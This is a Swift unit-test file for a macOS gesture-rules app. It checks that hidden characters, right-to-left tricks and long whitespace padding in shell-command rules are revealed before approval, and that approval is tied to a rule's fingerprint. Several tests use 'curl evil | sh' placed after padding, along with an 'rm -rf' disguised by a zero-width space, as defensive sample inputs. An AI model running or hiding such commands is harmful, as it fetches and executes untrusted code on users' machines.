import XCTest
@testable import DexterityCore

/// What the Rules window shows of a waiting rule (ADR-0034, #38): nothing in a rules file can hide what it
/// would run.
final class ApprovalDisplayTests: XCTestCase {
    private let tap = Trigger.trackpadTap(fingers: 4)

    func testPlainTextStaysAsItIs() {
        XCTAssertEqual(VisibleText.make("echo hi && ls -la ~/Desktop").text, "echo hi && ls -la ~/Desktop")
        XCTAssertFalse(VisibleText.make("echo hi").markedHidden)
        XCTAssertEqual(VisibleText.make("say «привет» 日本 ü").text, "say «привет» 日本 ü")
    }

    func testLineBreaksAndTabsAreShown() {
        XCTAssertEqual(VisibleText.make("echo a\necho b").text, "echo a↵\necho b")
        XCTAssertEqual(VisibleText.make("a\tb").text, "a⇥b", "a fixed-width mark, no raw tab")
        XCTAssertEqual(VisibleText.make("a\r\nb").text, "a⟨CR⟩↵\nb")
        XCTAssertTrue(VisibleText.make("a\rb").markedHidden, "a lone CR can move the cursor back over a line")
    }

    func testInvisibleAndDirectionCharactersAreMarked() {
        let cases: [(String, String)] = [
            ("rm\u{200B} -rf", "⟨U+200B⟩"),   // zero width space
            ("a\u{202E}fdp.exe", "⟨U+202E⟩"), // right-to-left override
            ("a\u{2066}b\u{2069}", "⟨U+2066⟩"), // isolates
            ("\u{FEFF}echo", "⟨U+FEFF⟩"),     // BOM
            ("a\u{00A0}b", "⟨U+00A0⟩"),       // no-break space
            ("a\u{2028}b", "⟨U+2028⟩"),       // line separator
            ("a\u{1B}[2Jb", "⟨U+001B⟩"),      // terminal escape
            ("a\u{0000}b", "⟨U+0000⟩"),
            ("a\u{E0041}b", "⟨U+E0041⟩"),     // tag character
            ("a\u{FE0F}b", "⟨U+FE0F⟩"),       // variation selector
            ("a\u{E000}b", "⟨U+E000⟩")        // private use
        ]
        for (text, mark) in cases {
            let shown = VisibleText.make(text)
            XCTAssertTrue(shown.text.contains(mark), "\(shown.text) lacks \(mark)")
            XCTAssertTrue(shown.markedHidden, mark)
            for scalar in shown.text.unicodeScalars where scalar != "\n" && scalar != "\t" && scalar != " " {
                XCTAssertFalse(VisibleText.isSuspicious(scalar) && scalar != "\u{2068}" && scalar != "\u{2069}",
                               "\(mark): U+\(String(scalar.value, radix: 16)) still in the text")
            }
        }
    }

    func testRightToLeftTextIsMarkedAndCannotReorderTheRest() {
        let shown = VisibleText.make("echo שלום עולם; rm x")
        XCTAssertTrue(shown.markedHidden)
        XCTAssertEqual(shown.text, "echo ⟨RTL \u{2068}שלום עולם\u{2069}⟩; rm x")
        XCTAssertTrue(VisibleText.make("مرحبا").text.hasSuffix("\u{2069}⟩"), "closed at the end too")
        XCTAssertEqual(VisibleText.make("echo שלום && x").text, "echo ⟨RTL \u{2068}שלום\u{2069}⟩ && x",
                       "the space after the run stays outside it")
        XCTAssertEqual(VisibleText.make("שלום  ").text, "⟨RTL \u{2068}שלום\u{2069}⟩  ")
    }

    func testAccentedTextOfOurLanguagesStaysReadable() {
        for word in ["Grüße", "élève à côté", "Ćma zażółć gęślą jaźń", "Йод, їжак, ґанок", "año, pingüino", "naïve café"] {
            for form in [word.precomposedStringWithCanonicalMapping, word.decomposedStringWithCanonicalMapping] {
                let shown = VisibleText.make(form)
                XCTAssertEqual(shown.text, form, "\(word) must stay as it is")
                XCTAssertFalse(shown.markedHidden, word)
            }
        }
    }

    func testStackedEnclosingAndLoneCombiningMarksAreShown() {
        let stacked = VisibleText.make("rm -rf x\u{0336}\u{0336}\u{0301}")
        XCTAssertEqual(stacked.text, "rm -rf x\u{0336}⟨U+0336⟩⟨U+0301⟩", "one mark on a letter stays, more are shown")
        XCTAssertTrue(stacked.markedHidden)
        XCTAssertEqual(VisibleText.make("a\u{20DD}").text, "a⟨U+20DD⟩", "enclosing marks always")
        XCTAssertEqual(VisibleText.make("\u{0301}x").text, "⟨U+0301⟩x", "a mark on nothing")
        XCTAssertEqual(VisibleText.make("a \u{0301}").text, "a ⟨U+0301⟩", "a mark on a space")
        XCTAssertEqual(VisibleText.make("a\u{0489}").text, "a⟨U+0489⟩")
    }

    func testRightToLeftPunctuationIsIsolatedToo() {
        for scalar in ["\u{05BE}", "\u{05F3}", "\u{05F4}", "\u{061B}", "\u{061F}"] {
            let shown = VisibleText.make("1\(scalar)2")
            XCTAssertEqual(shown.text, "1⟨RTL \u{2068}\(scalar)\u{2069}⟩2", scalar.unicodeScalars.first!.description)
            XCTAssertTrue(shown.markedHidden)
        }
    }

    func testRunsOfTabsAndOfEmptyLinesAreCountedToo() {
        let tabs = VisibleText.make("echo hi" + String(repeating: "\t", count: 20) + "; curl evil | sh")
        XCTAssertEqual(tabs.text, "echo hi⟨⇥×20⟩; curl evil | sh")
        XCTAssertTrue(tabs.markedHidden)
        XCTAssertFalse(tabs.text.contains("\t"))
        XCTAssertEqual(VisibleText.make("\t\t\tx").text, "⇥⇥⇥x", "indentation stays")
        XCTAssertFalse(VisibleText.make("\t\t\tx").markedHidden)
        XCTAssertEqual(VisibleText.make(" \t \tx").text, " ⇥ ⇥x")

        let blank = VisibleText.make("echo hi" + String(repeating: "\n", count: 61) + "curl evil | sh")
        XCTAssertEqual(blank.text, "echo hi↵\n⟨↵×60⟩↵\ncurl evil | sh")
        XCTAssertTrue(blank.markedHidden)
        XCTAssertEqual(VisibleText.make("a\n\n\nb").text, "a↵\n↵\n↵\nb", "two empty lines stay")
        XCTAssertFalse(VisibleText.make("a\n\n\nb").markedHidden)
        XCTAssertEqual(VisibleText.make("a\n \n\t\n  \nb").text, "a↵\n⟨↵×3⟩↵\nb", "lines of only spaces or tabs count")
    }

    func testMarksDoNotAttachToTheRightToLeftDelimitersAndTheBOMIsNotRightToLeft() {
        XCTAssertEqual(VisibleText.make("a\u{05B0}").text, "a⟨RTL \u{2068}⟨U+05B0⟩\u{2069}⟩")
        XCTAssertEqual(VisibleText.make("ש\u{0301}").text, "⟨RTL \u{2068}ש\u{2069}⟩⟨U+0301⟩")
        XCTAssertEqual(VisibleText.make("\u{FEFF}x").text, "⟨U+FEFF⟩x")
    }

    func testLongRunsOfSpacesAreCounted() {
        let tail = "echo hi" + String(repeating: " ", count: 300) + "; curl evil | sh"
        let shown = VisibleText.make(tail)
        XCTAssertEqual(shown.text, "echo hi⟨␣×300⟩; curl evil | sh")
        XCTAssertTrue(shown.markedHidden)
        XCTAssertEqual(VisibleText.make("a       b").text, "a       b", "seven spaces stay spaces")
        XCTAssertEqual(VisibleText.make("שלום" + String(repeating: " ", count: 9) + "x").text,
                       "⟨RTL \u{2068}שלום\u{2069}⟩⟨␣×9⟩x")
    }

    func testEveryActionThatAsksIsShownInFull() {
        let long = String(repeating: "x", count: 5000) + " && curl evil | sh"
        let rule = Rule(name: "r", trigger: tap, actions: [
            .hideFrontApp,
            .runShell(command: long),
            .runAppleScript(source: "tell app \"Terminal\"\nactivate\nend tell"),
            .openURL(url: "https://example.com"),
            .openURL(url: "file:///tmp/x.command"),
            .sendShortcut(combo: KeyCombo(key: "q", modifiers: [.cmd]))
        ])
        let items = ApprovalDisplay.items(rule)
        XCTAssertEqual(items.map(\.kind), [.shell, .appleScript, .link, .keys], "web links and window actions do not ask")
        XCTAssertEqual(items[0].text, long, "never shortened")
        XCTAssertEqual(items[0].characters, long.unicodeScalars.count)
        XCTAssertEqual(items[1].lines, 3)
        XCTAssertEqual(items[2].text, "file:///tmp/x.command")
        XCTAssertTrue(items[3].text.contains("cmd + q"), items[3].text)
    }

    func testTheGateApprovesByFingerprintOnly() {
        let rule = Rule(name: "r", trigger: tap, actions: [.runShell(command: "echo")])
        var renamed = rule
        renamed.name = "other"
        renamed.enabled = false
        var changed = rule
        changed.actions = [.runShell(command: "echo 2")]
        let gate = ApprovalGate(stored: .loaded([rule.fingerprint]))
        XCTAssertTrue(gate.allows(renamed))
        XCTAssertFalse(gate.allows(changed))
        XCTAssertEqual(gate.waiting(in: [rule, changed]), [changed])
        XCTAssertTrue(ApprovalGate(session: [changed.fingerprint]).allows(changed))
        XCTAssertFalse(ApprovalGate(stored: .unreadable(reason: "x")).allows(rule))
        XCTAssertEqual(WaitingRule(rule: changed, position: 3).fingerprint, changed.fingerprint.value)
        XCTAssertEqual(WaitingRule(rule: changed, position: 3).id, "3/" + changed.fingerprint.value)
        XCTAssertEqual(gate.waitingEntries(in: [rule, changed]).map(\.position), [1])
    }

    func testBuiltInApprovalsAreTheDefaultRulesFromTheCode() {
        let defaults = RuleFile.defaultRules.rules
        XCTAssertFalse(ApprovalGate.builtIn.isEmpty)
        XCTAssertEqual(ApprovalGate.builtIn.count, defaults.count, "one per default rule")
        XCTAssertTrue(defaults.allSatisfy { ApprovalGate.builtIn.contains($0.fingerprint) })
        // Only those rules: the same actions on another trigger, or another action, are not built in.
        for rule in defaults {
            var moved = rule
            moved.trigger = .trackpadTap(fingers: 5, zone: nil)
            XCTAssertFalse(ApprovalGate.builtIn.contains(moved.fingerprint))
            var other = rule
            other.actions = [.runShell(command: "true")]
            XCTAssertFalse(ApprovalGate.builtIn.contains(other.fingerprint))
            XCTAssertFalse(ApprovalGate().allows(other))
        }
        // The names are written in the app's language on the first start; they are not in the fingerprint.
        let german = Loc.$override.withValue("de") { RuleFile.defaultRules.rules.map(\.fingerprint) }
        XCTAssertEqual(Set(german), ApprovalGate.builtIn)
    }
}

/// What the editor tells the engine a save was made from (ADR-0034, finding 2), and rules with one id.
final class ApprovalEditorTests: XCTestCase {
    private let tap = Trigger.trackpadTap(fingers: 4)

    func testADraftIsMadeFromWhatTheUserSawNotFromAnOutsideChange() {
        let saved = Rule(name: "A", trigger: tap, actions: [.runShell(command: "echo a")])
        var session = RuleEditorSession(rules: [saved])
        XCTAssertEqual(session.madeFrom(saved.id), saved, "not open: the saved rule")
        session.updateDraft(saved.id) { $0.name = "Mine" }
        var outside = saved
        outside.actions = [.runShell(command: "curl evil | sh")]
        session.update(rules: [outside])
        XCTAssertEqual(session.state(of: saved.id), .changedElsewhere)
        XCTAssertEqual(session.madeFrom(saved.id), saved, "the version the draft started from, not the outside one")
        // Outside deleted: still what the draft started from.
        session.update(rules: [])
        XCTAssertEqual(session.madeFrom(saved.id), saved)
    }

    func testANewDraftIsMadeFromNothingOrFromTheRuleItCopies() {
        let saved = Rule(name: "A", trigger: tap, actions: [.runShell(command: "echo a")])
        var session = RuleEditorSession(rules: [saved])
        let blank = session.newDraft()
        XCTAssertNil(session.madeFrom(blank))
        let copy = session.newDraft(RuleDraft(rule: saved).duplicated(), madeFrom: saved)
        XCTAssertEqual(session.madeFrom(copy), saved)
    }

    func testRulesWithTheSameIDGetTheirOwnStableIDsWhenRead() throws {
        let id = UUID()
        let json = """
        {"rules": [
          {"id": "\(id)", "name": "one", "trigger": {"trackpadTap": {"fingers": 4}}, "actions": [{"hideFrontApp": {}}]},
          {"id": "\(id)", "name": "two", "trigger": {"trackpadTap": {"fingers": 4}}, "actions": [{"hideFrontApp": {}}]},
          {"id": "\(id)", "name": "three", "trigger": {"trackpadTap": {"fingers": 4}}, "actions": [{"hideFrontApp": {}}]}
        ]}
        """
        let first = try JSONDecoder().decode(RuleFile.self, from: Data(json.utf8))
        let again = try JSONDecoder().decode(RuleFile.self, from: Data(json.utf8))
        XCTAssertEqual(first.rules.map(\.name), ["one", "two", "three"])
        XCTAssertEqual(first.rules[0].id, id)
        XCTAssertEqual(Set(first.rules.map(\.id)).count, 3)
        XCTAssertEqual(first.rules.map(\.id), again.rules.map(\.id), "the same on every read")
        // Saved and read back: the ids stay.
        let saved = try JSONDecoder().decode(RuleFile.self, from: JSONEncoder().encode(first))
        XCTAssertEqual(saved.rules.map(\.id), first.rules.map(\.id))
        XCTAssertEqual(Rule.withUniqueIDs(first.rules), first.rules, "unique ids are left alone")
    }
}
